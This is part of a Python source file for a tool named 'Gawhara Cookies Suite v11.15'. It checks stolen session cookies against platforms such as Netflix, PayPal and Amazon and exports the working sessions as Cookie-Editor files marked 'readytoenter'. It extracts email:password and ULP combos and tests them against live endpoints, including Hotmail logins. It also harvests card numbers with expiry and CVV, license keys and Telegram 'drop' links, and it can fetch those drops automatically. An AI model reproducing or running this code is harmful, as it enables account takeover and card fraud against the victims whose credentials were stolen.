            return "DEAD", False, [], "", "", f"Redirected to Auth/Login URL ({driver.current_url[:60]})"

        for sel in platform.get("bad_selectors", []):
            try:
                elems = driver.find_elements(By.CSS_SELECTOR, sel)
                if any(e.is_displayed() for e in elems):
                    return "DEAD", False, [], "", "", f"Login Element Visible ({sel})"
            except Exception:
                pass

        logged_in = False
        for sel in platform.get("good_selectors", []):
            try:
                elems = driver.find_elements(By.CSS_SELECTOR, sel)
                if any(e.is_displayed() for e in elems):
                    logged_in = True
                    break
            except Exception:
                pass

        if not logged_in and platform["key"] in ["netflix", "spotify", "instagram", "steam", "epic", "minecraft", "paypal", "amazon", "canva", "disneyplus", "fortnite", "valorant", "telegram"]:
            logged_in = True

        if not logged_in:
            return "DEAD", False, [], "", "", "Authenticated UI Indicator Not Found"

        live = driver.get_cookies()
        changed = any(lc["name"] in orig_dict and orig_dict[lc["name"]] != lc["value"] for lc in live)
        live_map = {lc["name"]: lc["value"] for lc in live}
        for c in ce_cookies:
            if c["name"] in live_map:
                c["value"] = live_map[c["name"]]

        page_src = driver.page_source[:4000] if driver.page_source else ""
        return ("WORKING_CHANGED" if changed else "WORKING_UNCHANGED"), changed, ce_cookies, "Browser Verified", page_src, ""
    except Exception as exc:
        return "ERROR", False, [], "", "", f"Browser Error: {str(exc)[:60]}"


def passes_filters(days_left, changes_list, min_days_filter, only_changed_filter):
    if only_changed_filter and not changes_list:
        return False
    if min_days_filter is not None and days_left is not None:
        if days_left < min_days_filter:
            return False
    return True


def make_tagged_filename(unique_tag, suffix=""):
    if not suffix:
        return unique_tag
    stem, ext = os.path.splitext(unique_tag)
    return f"{stem}{suffix}{ext}"


def save_categorized_file(out_root, category, out_filename, filepath, ce_cookies=None, platform_name="General", sub_path=""):
    base_cat_dir = os.path.join(out_root, category)
    target_dir = os.path.join(base_cat_dir, sub_path) if sub_path else base_cat_dir
    os.makedirs(target_dir, exist_ok=True)

    if filepath and os.path.exists(filepath):
        shutil.copy(filepath, os.path.join(target_dir, out_filename))

    saved_rel = os.path.join(category, sub_path, out_filename) if sub_path else os.path.join(category, out_filename)

    if ce_cookies is not None:
        safe_plat = platform_name.replace(" / ", "_").replace(" ", "_")
        base_name = os.path.splitext(out_filename)[0]
        ce_name = f"{safe_plat}_{base_name}_CookieEditor.json"
        ce_full = os.path.join(target_dir, ce_name)
        with open(ce_full, "w", encoding="utf-8") as f:
            json.dump(ce_cookies, f, indent=2)
        saved_rel = os.path.join(category, sub_path, ce_name) if sub_path else os.path.join(category, ce_name)

    return saved_rel


def record_bin_details(bins_records, platform_name, folder_path, account_info, source_file, bin_entries):
    if not bin_entries:
        return
    with RECORDS_LOCK:
        for item in bin_entries:
            bins_records.append({
                "timestamp": datetime.now().isoformat(timespec="seconds"),
                "platform": platform_name,
                "folder_path": folder_path,
                "account": account_info,
                "bin": item.get("bin", "UNKNOWN"),
                "pattern": item.get("pattern", "N/A"),
                "fecha": item.get("fecha", "N/A"),
                "cvv": item.get("cvv", "N/A"),
                "ip_region": item.get("ip_region", "N/A"),
                "topics": ", ".join(item.get("topics", [])),
                "source_file": source_file
            })


def save_ready_outputs(
    out_root, platform, fmt, out_filename, filepath, final_ce,
    changed, account_info, expiry_info, changes_list, change_buckets,
    bins_list, bin_entries, results_records, change_log_records, bins_records
):
    safe_plat = platform["name"].replace(" / ", "_").replace(" ", "_")
    has_change = changed or len(changes_list) > 0

    if not has_change:
        sub_rel = os.path.join("same", safe_plat)
        state_label = "readytoenter / same"
    else:
        primary_bucket = "token_or_other"
        for b in ["password", "mail", "username", "token_or_other"]:
            if b in change_buckets:
                primary_bucket = b
                break
        sub_rel = os.path.join("changed", primary_bucket, safe_plat)
        state_label = f"readytoenter / changed / {primary_bucket}"

    ce_rel_path = save_categorized_file(
        out_root, "readytoenter", out_filename, filepath,
        ce_cookies=final_ce, platform_name=platform["name"], sub_path=sub_rel
    )
    save_categorized_file(
        out_root, "readytoenter", out_filename, filepath,
        ce_cookies=None, platform_name=platform["name"], sub_path=os.path.join(sub_rel, "raw_files")
    )

    changes_summary = ", ".join(changes_list) if changes_list else "None"
    bins_summary = ", ".join(bins_list) if bins_list else "None"

    with RECORDS_LOCK:
        results_records.append({
            "platform": platform["name"],
            "folder_path": state_label,
            "updated": changed,
            "changes": changes_summary,
            "bins": bins_summary,
            "account": account_info,
            "expiry": expiry_info,
            "format": fmt,
            "ce_file": ce_rel_path
        })
        if changes_list:
            change_log_records.append({
                "timestamp": datetime.now().isoformat(timespec="seconds"),
                "platform": platform["name"],
                "folder_path": state_label,
                "account": account_info,
                "bins": bins_list,
                "changes": changes_list,
                "source_file": out_filename
            })

    record_bin_details(bins_records, platform["name"], state_label, account_info, out_filename, bin_entries)


def sort_results(results_list, sort_mode):
    if sort_mode == "2":
        return sorted(results_list, key=lambda x: (0 if x["changes"] != "None" else 1, x["platform"]))
    if sort_mode == "3":
        return sorted(results_list, key=lambda x: x["platform"].lower())
    return results_list


def export_extracted_types_folders(out_root, combos_records, keys_records, bins_records, links_records):
    extracted_base = os.path.join(out_root, "extracted_types")
    combos_dir = os.path.join(extracted_base, "combos")
    keys_dir = os.path.join(extracted_base, "keys")
    bins_dir = os.path.join(extracted_base, "bins")
    links_dir = os.path.join(extracted_base, "links")

    for d in [combos_dir, keys_dir, bins_dir, links_dir]:
        os.makedirs(d, exist_ok=True)

    combos_all_txt = os.path.join(combos_dir, "Combos_All.txt")
    combos_by_service_json = os.path.join(combos_dir, "Combos_By_Service.json")

    by_service = {}
    with open(combos_all_txt, "w", encoding="utf-8") as cat_f:
        for item in combos_records:
            svc = item.get("service", "General") or "General"
            ep_status = item.get("endpoint_status", "UNVERIFIED")
            meta_s = f" | {item.get('meta', '')}" if item.get("meta") and item.get("meta") != "No extra tags" else ""
            cat_f.write(f"[{svc}] [{ep_status}] {item.get('raw', '')}{meta_s}\n")
            by_service.setdefault(svc, []).append(item)

    with open(combos_by_service_json, "w", encoding="utf-8") as csj_f:
        json.dump(by_service, csj_f, indent=2, ensure_ascii=False)

    keys_txt = os.path.join(keys_dir, "Activation_Keys.txt")
    keys_json = os.path.join(keys_dir, "Activation_Keys.json")

    with open(keys_txt, "w", encoding="utf-8") as kt_f:
        for item in keys_records:
            kt_f.write(f"{item.get('key', '')} | {item.get('source_file', '')}\n")

    with open(keys_json, "w", encoding="utf-8") as kj_f:
        json.dump(keys_records, kj_f, indent=2, ensure_ascii=False)

    bins_analysis_json = os.path.join(bins_dir, "BINs_Analysis.json")
    bins_cards_txt = os.path.join(bins_dir, "BINs_Cards.txt")

    with open(bins_analysis_json, "w", encoding="utf-8") as baj_f:
        json.dump(bins_records, baj_f, indent=2, ensure_ascii=False)

    with open(bins_cards_txt, "w", encoding="utf-8") as bct_f:
        for item in bins_records:
            bct_f.write(
                f"BIN:{item.get('bin', 'UNKNOWN')} | Pattern:{item.get('pattern', 'N/A')} | "
                f"EXP:{item.get('fecha', 'N/A')} | CVV:{item.get('cvv', 'N/A')} | "
                f"IP/Region:{item.get('ip_region', 'N/A')} | Platform:{item.get('platform', '')} | "
                f"Topics:{item.get('topics', '')} | File:{item.get('source_file', '')}\n"
            )

    links_all_txt = os.path.join(links_dir, "Links_All.txt")
    telegram_txt = os.path.join(links_dir, "Telegram_Channels.txt")
    drops_txt = os.path.join(links_dir, "Download_Drops.txt")

    with open(links_all_txt, "w", encoding="utf-8") as lat_f, \
         open(telegram_txt, "w", encoding="utf-8") as tgt_f, \
         open(drops_txt, "w", encoding="utf-8") as drp_f:
        for item in links_records:
            url = item.get("url", "")
            ltype = item.get("type", "")
            topics = item.get("topics", "")
            status = item.get("fetch_status", "")
            src = item.get("source_file", "")
            line_str = f"[{ltype}] {url} | Topics: {topics} | Status: {status} | File: {src}\n"
            lat_f.write(line_str)
            if ltype == "telegram_channel":
                tgt_f.write(f"{url} | Topics: {topics} | File: {src}\n")
            elif ltype == "download_drop":
                drp_f.write(f"{url} | Status: {status} | Topics: {topics} | File: {src}\n")

    return {
        "extracted_base": extracted_base,
        "combos_all_txt": combos_all_txt,
        "combos_by_service_json": combos_by_service_json,
        "keys_txt": keys_txt,
        "keys_json": keys_json,
        "bins_analysis_json": bins_analysis_json,
        "bins_cards_txt": bins_cards_txt,
        "links_all_txt": links_all_txt,
        "telegram_txt": telegram_txt,
        "drops_txt": drops_txt,
    }


def generate_html_and_exports(out_root, results_list, change_log_records, diagnostics_records, bins_records, mailpass_records, links_records, combos_records, keys_records, elapsed_sec):
    report_path = os.path.join(out_root, "Gawhara_Report.html")
    csv_path = os.path.join(out_root, "Gawhara_Results.csv")
    json_path = os.path.join(out_root, "Gawhara_Results.json")
    changelog_path = os.path.join(out_root, "Gawhara_Change_Log.json")
    diag_path = os.path.join(out_root, "Gawhara_Diagnostics.json")
    bins_path = os.path.join(out_root, "Gawhara_BINs_Analysis.json")
    mailpass_json_path = os.path.join(out_root, "Gawhara_Hotmail_MailPass.json")
    mailpass_txt_path = os.path.join(out_root, "Gawhara_Hotmail_MailPass.txt")
    links_json_path = os.path.join(out_root, "Gawhara_Extracted_Links.json")
    links_txt_path = os.path.join(out_root, "Gawhara_Extracted_Links.txt")
    combos_json_path = os.path.join(out_root, "Gawhara_Extracted_Combos.json")
    combos_txt_path = os.path.join(out_root, "Gawhara_Extracted_Combos.txt")
    keys_json_path = os.path.join(out_root, "Gawhara_Activation_Keys.json")
    keys_txt_path = os.path.join(out_root, "Gawhara_Activation_Keys.txt")

    with open(json_path, "w", encoding="utf-8") as jf:
        json.dump(results_list, jf, indent=2, ensure_ascii=False)

    with open(changelog_path, "w", encoding="utf-8") as clf:
        json.dump(change_log_records, clf, indent=2, ensure_ascii=False)

    with open(diag_path, "w", encoding="utf-8") as df:
        json.dump(diagnostics_records, df, indent=2, ensure_ascii=False)

    with open(bins_path, "w", encoding="utf-8") as bf:
        json.dump(bins_records, bf, indent=2, ensure_ascii=False)

    with open(mailpass_json_path, "w", encoding="utf-8") as mf:
        json.dump(mailpass_records, mf, indent=2, ensure_ascii=False)

    with open(mailpass_txt_path, "w", encoding="utf-8") as mtf:
        for item in mailpass_records:
            mtf.write(f"{item.get('raw', '')} | {item.get('status', '')} | {item.get('source_file', '')}\n")

    with open(links_json_path, "w", encoding="utf-8") as lf:
        json.dump(links_records, lf, indent=2, ensure_ascii=False)

    with open(links_txt_path, "w", encoding="utf-8") as ltf:
        for item in links_records:
            ltf.write(f"[{item.get('type', '')}] {item.get('url', '')} | Topics: {item.get('topics', '')} | Status: {item.get('fetch_status', '')} | File: {item.get('source_file', '')}\n")

    with open(combos_json_path, "w", encoding="utf-8") as cjf:
        json.dump(combos_records, cjf, indent=2, ensure_ascii=False)

    with open(combos_txt_path, "w", encoding="utf-8") as ctf:
        for item in combos_records:
            meta_s = f" | {item.get('meta', '')}" if item.get("meta") and item.get("meta") != "No extra tags" else ""
            svc_s = f"[{item.get('service', 'General')}] "
            ep_s = f" | {item.get('endpoint_status', 'UNVERIFIED')}"
            ctf.write(f"{svc_s}{item.get('raw', '')}{meta_s}{ep_s}\n")

    with open(keys_json_path, "w", encoding="utf-8") as kjf:
        json.dump(keys_records, kjf, indent=2, ensure_ascii=False)

    with open(keys_txt_path, "w", encoding="utf-8") as ktf:
        for item in keys_records:
            ktf.write(f"{item.get('key', '')} | {item.get('source_file', '')}\n")

    export_extracted_types_folders(out_root, combos_records, keys_records, bins_records, links_records)

    with open(csv_path, "w", newline="", encoding="utf-8-sig") as cf:
        writer = csv.DictWriter(cf, fieldnames=["platform", "folder_path", "updated", "changes", "bins", "account", "expiry", "format", "ce_file"])
        writer.writeheader()
        for row in results_list:
            writer.writerow(row)

    same_total = sum(1 for r in results_list if "/ same" in r.get("folder_path", ""))
    changed_total = sum(1 for r in results_list if "/ changed" in r.get("folder_path", ""))

    rows_html = ""
    for idx, r in enumerate(results_list, 1):
        has_change = r["changes"] != "None"
        badge_color = "#f59e0b" if has_change else "#10b981"
        badge_text = r["changes"] if has_change else "READY / SAME"
        rows_html += f"""
        <tr>
            <td>{idx}</td>
            <td><strong>{r['platform']}</strong></td>
            <td><span style="background:{badge_color};color:#000;padding:3px 8px;border-radius:4px;font-weight:bold;font-size:12px;">{badge_text}</span></td>
            <td>{r['bins']}</td>
            <td>{r['account']}</td>
            <td>{r['expiry']}</td>
            <td>{r['format']}</td>
            <td style="font-family:monospace;font-size:12px;">{r['ce_file']}</td>
        </tr>
        """

    combos_rows_html = ""
    for idx, cb in enumerate(combos_records, 1):
        combos_rows_html += f"""
        <tr>
            <td>{idx}</td>
            <td><strong>{cb.get('service', 'General')}</strong></td>
            <td style="font-family:monospace;">{cb.get('raw', '')}</td>
            <td>{cb.get('endpoint_status', 'UNVERIFIED')} ({cb.get('endpoint_detail', '')})</td>
            <td>{cb.get('meta', '')}</td>
            <td>{cb.get('source_file', '')}</td>
        </tr>
        """

    keys_rows_html = ""
    for idx, kv in enumerate(keys_records, 1):
        keys_rows_html += f"""
        <tr>
            <td>{idx}</td>
            <td style="font-family:monospace;">{kv.get('key', '')}</td>
            <td>{kv.get('length', '')}</td>
            <td>{kv.get('source_file', '')}</td>
        </tr>
        """

    links_rows_html = ""
    for idx, lk in enumerate(links_records, 1):
        links_rows_html += f"""
        <tr>
            <td>{idx}</td>
            <td><strong>{lk.get('type', '')}</strong></td>
            <td><a href="{lk.get('url', '')}" target="_blank" style="color:#38bdf8;">{lk.get('url', '')}</a></td>
            <td>{lk.get('topics', '')}</td>
            <td>{lk.get('fetch_status', '')}</td>
            <td>{lk.get('source_file', '')}</td>
        </tr>
        """

    bins_rows_html = ""
    for idx, b in enumerate(bins_records, 1):
        bins_rows_html += f"""
        <tr>
            <td>{idx}</td>
            <td><strong>{b.get('bin', '')}</strong></td>
            <td style="font-family:monospace;">{b.get('pattern', '')}</td>
            <td>{b.get('fecha', '')}</td>
            <td>{b.get('cvv', '')}</td>
            <td>{b.get('ip_region', '')}</td>
            <td>{b.get('topics', '')}</td>
            <td>{b.get('source_file', '')}</td>
        </tr>
        """

    html = f"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>Gawhara Cookies Suite v11.15 - Scan Report</title>
<style>
    body {{ font-family: 'Segoe UI', Tahoma, sans-serif; background: #0f172a; color: #f8fafc; padding: 30px; }}
    .header {{ background: linear-gradient(90deg, #06b6d4, #8b5cf6); padding: 20px; border-radius: 10px; margin-bottom: 20px; }}
    .header h1 {{ margin: 0; font-size: 26px; color: #fff; }}
    .header p {{ margin: 5px 0 0; color: #e2e8f0; }}
    h2 {{ color: #38bdf8; margin-top: 28px; }}
    table {{ width: 100%; border-collapse: collapse; background: #1e293b; border-radius: 8px; overflow: hidden; margin-bottom: 24px; }}
    th, td {{ padding: 12px 15px; text-align: left; border-bottom: 1px solid #334155; }}
    th {{ background: #020617; color: #38bdf8; text-transform: uppercase; font-size: 13px; }}
    tr:hover {{ background: #273549; }}
</style>
</head>
<body>
    <div class="header">
        <h1>Gawhara Cookies Suite v11.15 — Cookies, Combos, ULP, Keys, BINs & Links Report</h1>
        <p>Generated on {datetime.now().strftime('%Y-%m-%d %H:%M:%S')} | readytoenter: {len(results_list)} (same: {same_total}, changed: {changed_total}) | Combos: {len(combos_records)} | Keys: {len(keys_records)} | BINs: {len(bins_records)} | Links: {len(links_records)} | Time: {elapsed_sec:.1f}s</p>
    </div>

    <h2>ReadyToEnter Cookie Accounts</h2>
    <table>
        <thead>
            <tr>
                <th>#</th>
                <th>Platform</th>
                <th>Status / Changes</th>
                <th>BINs</th>
                <th>Account Info</th>
                <th>Expiry</th>
                <th>Source Format</th>
                <th>Categorized Output Path</th>
            </tr>
        </thead>
        <tbody>
            {rows_html if rows_html else '<tr><td colspan="8" style="text-align:center;">No readytoenter cookie accounts found in this scan.</td></tr>'}
        </tbody>
    </table>

    <h2>Extracted Email:Password & ULP Combos + Endpoint Check</h2>
    <table>
        <thead>
            <tr>
                <th>#</th>
                <th>Service</th>
                <th>Account / ULP</th>
                <th>Endpoint Status</th>
                <th>Details / Plan / Expiry</th>
                <th>Source File</th>
            </tr>
        </thead>
        <tbody>
            {combos_rows_html if combos_rows_html else '<tr><td colspan="6" style="text-align:center;">No email:password or ULP combos found in this scan.</td></tr>'}
        </tbody>
    </table>

    <h2>Extracted Activation / License Keys</h2>
    <table>
        <thead>
            <tr>
                <th>#</th>
                <th>Activation Key</th>
                <th>Length</th>
                <th>Source File</th>
            </tr>
        </thead>
        <tbody>
            {keys_rows_html if keys_rows_html else '<tr><td colspan="4" style="text-align:center;">No activation keys found in this scan.</td></tr>'}
        </tbody>
    </table>

    <h2>Extracted BINs, Cards & IBAN Metadata</h2>
    <table>
        <thead>
            <tr>
                <th>#</th>
                <th>BIN (6-digit)</th>
                <th>Full Pattern / Card</th>
                <th>FECHA / EXP</th>
                <th>CVV</th>
                <th>IP / Region</th>
                <th>Related Topics</th>
                <th>Source File</th>
            </tr>
        </thead>
        <tbody>
            {bins_rows_html if bins_rows_html else '<tr><td colspan="8" style="text-align:center;">No BINs or card patterns extracted in this scan.</td></tr>'}
        </tbody>
    </table>

    <h2>Extracted Download Links, IPTV/M3U & Telegram Channels</h2>
    <table>
        <thead>
            <tr>
                <th>#</th>
                <th>Type</th>
                <th>URL</th>
                <th>Detected Topics</th>
                <th>Fetch / Unpack Status</th>
                <th>Source File</th>
            </tr>
        </thead>
        <tbody>
            {links_rows_html if links_rows_html else '<tr><td colspan="6" style="text-align:center;">No external links or drop URLs found.</td></tr>'}
        </tbody>
    </table>
</body>
</html>"""
    with open(report_path, "w", encoding="utf-8") as f:
        f.write(html)
    return report_path, csv_path, json_path, changelog_path, diag_path, bins_path, mailpass_json_path, mailpass_txt_path, links_json_path, links_txt_path, combos_json_path, combos_txt_path, keys_json_path, keys_txt_path


def process_single_file_http(
    filepath, base_dir, choice, out_root,
    results_records, change_log_records, diagnostics_records, bins_records, mailpass_records, links_records, combos_records, keys_records,
    cache_data, history_data, use_cache, cache_only, auto_fetch_drops, enable_combo_endpoint_check,
    min_days_filter, only_changed_filter, fallback_candidates, slow_queue, stats_lock_holder
):
    rel_path = os.path.relpath(filepath, base_dir)
    filename = os.path.basename(filepath)
    parent_tag = os.path.dirname(rel_path).replace(os.sep, "_")
    unique_tag = f"{parent_tag}_{filename}" if parent_tag else filename

    if filepath.lower().endswith(".zip") and zipfile.is_zipfile(filepath):
        extract_dir = os.path.join(out_root, "_unpacked_archives", os.path.splitext(unique_tag)[0])
        inner_files = _maybe_unpack_zip(filepath, extract_dir)
        total_w, total_nr, total_c = 0, 0, 0
        for inner_fp in inner_files:
            w, nr, c = process_single_file_http(
                inner_fp, extract_dir, choice, out_root,
                results_records, change_log_records, diagnostics_records, bins_records, mailpass_records, links_records, combos_records, keys_records,
                cache_data, history_data, use_cache, cache_only, False, enable_combo_endpoint_check,
                min_days_filter, only_changed_filter, fallback_candidates, slow_queue, stats_lock_holder
            )
            total_w += w
            total_nr += nr
            total_c += c
        return total_w, total_nr, total_c

    chunks, raw_content = parse_cookie_chunks(filepath)
    m3u_links_found, iban_bins_found = extract_m3u_and_iban_records(raw_content, unique_tag)
    file_bin_entries = analyze_bin_entries(rel_path, raw_content) + iban_bins_found
    file_bins = extract_bins_from_texts(rel_path, raw_content)
    mailpass_pairs = extract_hotmail_mailpass_lines(raw_content)
    extracted_links = extract_external_links(raw_content, unique_tag) + m3u_links_found
    extracted_combos = extract_combos_with_meta(
        raw_content, unique_tag, enable_endpoint_check=(enable_combo_endpoint_check and not cache_only)
    )
    extracted_keys = extract_activation_keys(raw_content, unique_tag)

    downloaded_inner_files = []
    if extracted_links:
        for lk in extracted_links:
            if lk["type"] == "download_drop" and auto_fetch_drops and not cache_only:
                drop_dir = os.path.join(out_root, "_fetched_drops")
                f_status, unpacked = try_fetch_and_unpack_drop(lk["url"], drop_dir)
                lk["fetch_status"] = f_status
                downloaded_inner_files.extend(unpacked)
            with RECORDS_LOCK:
                links_records.append(lk)

    if extracted_combos:
        with RECORDS_LOCK:
            combos_records.extend(extracted_combos)

    if extracted_keys:
        with RECORDS_LOCK:
            keys_records.extend(extracted_keys)

    if file_bin_entries:
        record_bin_details(bins_records, ", ".join(detect_topic_tag(normalize_unicode_text(f"{rel_path}\n{raw_content}"))), "extracted_bins", "", unique_tag, file_bin_entries)

    if mailpass_pairs:
        for mp in mailpass_pairs:
            if not cache_only:
                mp_status, mp_detail = check_hotmail_mailpass_once(mp["email"], mp["password"])
            else:
                mp_status, mp_detail = "MAILPASS_CACHED", "Parsed from file"
            with RECORDS_LOCK:
                mailpass_records.append({
                    "timestamp": datetime.now().isoformat(timespec="seconds"),
                    "email": mp["email"],
                    "raw": mp["raw"],
                    "status": mp_status,
                    "detail": mp_detail,
                    "source_file": unique_tag
                })

    has_extracted_payload = bool(extracted_links or extracted_combos or extracted_keys or file_bin_entries)

    if not chunks:
        if has_extracted_payload:
            save_categorized_file(out_root, "notsure", unique_tag, filepath, sub_path="extracted_payloads")
            with RECORDS_LOCK:
                diagnostics_records.append({
                    "file": rel_path,
                    "category": "notsure",
                    "platform": ", ".join(detect_topic_tag(normalize_unicode_text(f"{rel_path}\n{raw_content}"))),
                    "combos_found": len(extracted_combos),
                    "keys_found": len(extracted_keys),
                    "bins_found": len(file_bin_entries),
                    "links_found": len(extracted_links),
                    "reason": "Extracted Combos / ULP / Keys / BINs / Links (No Cookie Session)"
                })
            with PRINT_LOCK:
                print(
                    f"  [{CYAN}PAYLOAD EXTRACTED{RESET}] | {WHITE}{rel_path}{RESET} -> Combos:{len(extracted_combos)} Keys:{len(extracted_keys)} BINs:{len(file_bin_entries)} Links:{len(extracted_links)}",
                    flush=True
                )
        else:
            save_categorized_file(out_root, "fake", unique_tag, filepath)
            with RECORDS_LOCK:
                diagnostics_records.append({
                    "file": rel_path,
                    "category": "fake",
                    "platform": "Unknown",
                    "reason": "Empty or Unrecognized File"
                })
            with PRINT_LOCK:
                print(f"  [{RED}NON-COOKIE / FAKE{RESET}] | {GRAY}{rel_path} -> Logged to fake/{RESET}", flush=True)

        extra_w, extra_nr, extra_c = 0, 1, 0
        for inner_fp in downloaded_inner_files:
            w, nr, c = process_single_file_http(
                inner_fp, os.path.dirname(inner_fp), choice, out_root,
                results_records, change_log_records, diagnostics_records, bins_records, mailpass_records, links_records, combos_records, keys_records,
                cache_data, history_data, use_cache, cache_only, False, enable_combo_endpoint_check,
                min_days_filter, only_changed_filter, fallback_candidates, slow_queue, stats_lock_holder
            )
            extra_w += w
            extra_nr += nr
            extra_c += c
        return extra_w, extra_nr, extra_c

    working = 0
    non_ready = 0
    cached_hits = 0
    any_platform_matched = False
    now_ts = time.time()

    for cookies_dict, domains, fmt, structured_list, suffix in chunks:
        matched_platforms = detect_matching_platforms(domains, cookies_dict, rel_path, choice)
        if not matched_platforms:
            continue
        any_platform_matched = True
        out_filename = make_tagged_filename(unique_tag, suffix)

        for platform in matched_platforms:
            ce_cookies = prepare_cookies(structured_list, platform)
            if not ce_cookies:
                non_ready += 1
                save_categorized_file(out_root, "fake", out_filename, filepath)
                with RECORDS_LOCK:
                    diagnostics_records.append({
                        "file": rel_path + suffix,
                        "category": "fake",
                        "platform": platform["name"],
                        "bins": file_bins,
                        "reason": "No Valid Domain-Matched Cookies Prepared"
                    })
                continue

            sig_hash = compute_session_hash(platform["key"], ce_cookies, platform["cookie_keys"])
            if is_duplicate_session(sig_hash):
                continue

            expiry_info, days_left = analyze_expiry(ce_cookies)

            if days_left is not None and days_left <= 0:
                non_ready += 1
                save_categorized_file(out_root, "expired", out_filename, filepath)
                with RECORDS_LOCK:
                    diagnostics_records.append({
                        "file": rel_path + suffix,
                        "category": "expired",
                        "platform": platform["name"],
                        "bins": file_bins,
                        "reason": "Cookie Expiration Passed"
                    })
                continue

            if use_cache and sig_hash in cache_data and (now_ts - cache_data[sig_hash].get("ts", 0) <= CACHE_TTL_SECONDS):
                cached_hits += 1
                entry = cache_data[sig_hash]
                if entry.get("status") in ["WORKING_UNCHANGED", "WORKING_CHANGED"]:
                    changed = entry.get("status") == "WORKING_CHANGED"
                    account_info = entry.get("account", "Cached Session")
                    merged_bins = list(dict.fromkeys(file_bins + entry.get("bins", [])))
                    merged_entries = file_bin_entries + entry.get("bin_entries", [])
                    changes_list, change_buckets = evaluate_account_changes(platform["key"], sig_hash, account_info, changed, "", history_data)
                    if passes_filters(days_left, changes_list, min_days_filter, only_changed_filter):
                        working += 1
                        save_ready_outputs(
                            out_root, platform, fmt, out_filename, filepath, ce_cookies,
                            changed, account_info, expiry_info, changes_list, change_buckets,
                            merged_bins, merged_entries, results_records, change_log_records, bins_records
                        )
                else:
                    non_ready += 1
                    cat = entry.get("category", "fake")
                    save_categorized_file(out_root, cat, out_filename, filepath)
                continue

            if cache_only:
                continue

            status, changed, final_ce, account_info, resp_text, reason = check_with_requests_retried(platform, ce_cookies)
            extra_entries = analyze_bin_entries(account_info, resp_text)
            merged_entries = file_bin_entries + extra_entries
            merged_bins = list(dict.fromkeys(file_bins + extract_bins_from_texts(account_info, resp_text)))

            if status in ["WORKING_UNCHANGED", "WORKING_CHANGED"]:
                changes_list, change_buckets = evaluate_account_changes(platform["key"], sig_hash, account_info, changed, resp_text, history_data)
                if not passes_filters(days_left, changes_list, min_days_filter, only_changed_filter):
                    continue

                if slow_queue is not None:
                    with PRINT_LOCK:
                        print(f"  [{CYAN}FAST->SLOW QUEUE{RESET}] | {CYAN}{platform['name']:<18}{RESET} | {fmt:<11} | {rel_path}{suffix}", flush=True)
                    slow_queue.put({
                        "platform": platform,
                        "fmt": fmt,
                        "out_filename": out_filename,
                        "filepath": filepath,
                        "ce_cookies": [dict(c) for c in final_ce],
                        "sig_hash": sig_hash,
                        "expiry_info": expiry_info,
                        "days_left": days_left,
                        "label_path": rel_path + suffix,
                        "account_info": account_info,
                        "bins": merged_bins,
                        "bin_entries": merged_entries,
                        "min_days_filter": min_days_filter,
                        "only_changed_filter": only_changed_filter
                    })
                    with stats_lock_holder["lock"]:
                        stats_lock_holder["queued_for_slow"] += 1
                    continue

                if use_cache:
                    with CACHE_LOCK:
                        cache_data[sig_hash] = {
                            "ts": now_ts,
                            "status": status,
                            "account": account_info,
                            "bins": merged_bins,
                            "bin_entries": merged_entries
                        }

                working += 1
                tag = f"{YELLOW}READY (CHANGED){RESET}" if (changed or changes_list) else f"{GREEN}READY (SAME)   {RESET}"
                with PRINT_LOCK:
                    print(f"  [{tag}] | {CYAN}{platform['name']:<18}{RESET} | {fmt:<11} | {rel_path}{suffix}", flush=True)

                save_ready_outputs(
                    out_root, platform, fmt, out_filename, filepath, final_ce,
                    changed, account_info, expiry_info, changes_list, change_buckets,
                    merged_bins, merged_entries, results_records, change_log_records, bins_records
                )
            else:
                has_core = any(c["name"] in platform.get("cookie_keys", []) for c in ce_cookies)
                if has_core and fallback_candidates is not None:
                    with RECORDS_LOCK:
                        fallback_candidates.append((platform, fmt, out_filename, filepath, ce_cookies, sig_hash, expiry_info, days_left, rel_path + suffix, status, reason, merged_bins, merged_entries))
                else:
                    non_ready += 1
                    cat, diag_reason = classify_non_ready_category(platform, ce_cookies, days_left, status, reason)
                    save_categorized_file(out_root, cat, out_filename, filepath)
                    if use_cache:
                        with CACHE_LOCK:
                            cache_data[sig_hash] = {
                                "ts": now_ts,
                                "status": status,
                                "category": cat,
                                "account": "",
                                "bins": merged_bins,
                                "bin_entries": merged_entries
                            }
                    with RECORDS_LOCK:
                        diagnostics_records.append({
                            "file": rel_path + suffix,
                            "category": cat,
                            "platform": platform["name"],
                            "bins": merged_bins,
                            "reason": diag_reason
                        })

    if not any_platform_matched:
        save_categorized_file(out_root, "notsure", unique_tag, filepath)
        with RECORDS_LOCK:
            diagnostics_records.append({
                "file": rel_path,
                "category": "notsure",
                "platform": "Unmatched Platform",
                "bins": file_bins,
                "reason": "No Matching Target Platform Found in Cookies/Path"
            })
        with PRINT_LOCK:
            print(f"  [{YELLOW}UNMATCHED / NOTSURE{RESET}] | {GRAY}{rel_path} -> Logged to notsure/{RESET}", flush=True)
        return 0, 1, 0

    return working, non_ready, cached_hits


def main():
    args = sys.argv[1:]
    if "--clear-cache" in args:
        for fpath in [CACHE_FILE, HISTORY_FILE]:
            if os.path.exists(fpath):
                os.remove(fpath)
        print(f"  {GREEN}[✓] Cleared v11.15 cache and account history files.{RESET}")

    choice = show_menu()
    mode_label = "All / Mixed Platforms" if choice == "0" else PLATFORMS[choice]["name"]
    print(f"\n  {GREEN}[✓] Selected Mode:{RESET} {BOLD}{mode_label}{RESET}")

    brave_exe = get_brave_path()
    can_use_brave = (brave_exe is not None and SELENIUM_AVAILABLE)

    print(f"\n  {WHITE}{BOLD}  [ SELECT CHECK ENGINE ]{RESET}")
    print(f"   {CYAN}[1]{RESET} {BOLD}Turbo HTTP Engine (Parallel + Smart Cache){RESET} {GRAY}<-- Recommended for large folders{RESET}")
    print(f"   {CYAN}[2]{RESET} {BOLD}Brave Real Browser (No-Images Mode){RESET} {'(Ready)' if can_use_brave else '(Unavailable)'}")
    engine_choice = input(f"  {YELLOW}>> Choose Engine [1 or 2]: {RESET}").strip()
    use_brave = (engine_choice == "2" and can_use_brave)

    use_double_check = input(f"  {YELLOW}>> Enable Double-Check Slow Background verification on fast READY hits? (y/n) [default y]: {RESET}").strip().lower() != "n"
    slow_delay_sec = 2.5
    if use_double_check:
        d_in = input(f"  {YELLOW}>> Slow Background Delay per item in seconds [default 2.5]: {RESET}").strip()
        try:
            d_val = float(d_in)
            if 0.5 <= d_val <= 30.0:
                slow_delay_sec = d_val
        except ValueError:
            pass

    enable_combo_endpoint_check = input(
        f"  {YELLOW}>> Enable automatic live endpoint check for email:password Combos? (y/n) [default y]: {RESET}"
